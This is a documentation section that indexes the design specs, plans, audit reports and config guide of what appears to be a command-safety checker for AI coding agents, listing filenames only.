## 12. Source documents (history — read for rationale only)

`docs/superpowers/specs/`:
2026-05-15-architecture-design · 2026-05-15-complex-command-test-cases-design ·
2026-06-06-var-assignment-design · 2026-06-06-redirect-strictness-design ·
2026-06-15-codex-cli-support-design ·
2026-07-13-parameter-commands-and-editable-paths-design ·
2026-07-18-ast-aware-safe-expressions-design · 2026-07-18-design-revision-analysis ·
2026-07-19-agent-command-guidelines-design · 2026-07-25-path-branch-design ·
2026-07-25-strictness-gated-design · 2026-08-01-llm-second-opinion-design ·
2026-08-02-llm-second-opinion-phase2-design · 2026-08-02-llm-second-opinion-phase3-design ·
2026-12-18-ast-domain-cli-tools-python-design-v6 · 2026-12-18-ast-domain-cli-tools-python-spec-v6

Execution plans live in `docs/superpowers/plans/` (matching dates).
Audit reports: `docs/finding_1.md` (engine holes H1–H6), `docs/finding_2.md`
(per-case proof-read), `docs/tier-precedence-analysis.md` (read-only-vs-
modifying overlap; Option A spike, decision pending).
Config reference: `docs/config-json-guide.md`. Progress log: `PROGRESS.md`.
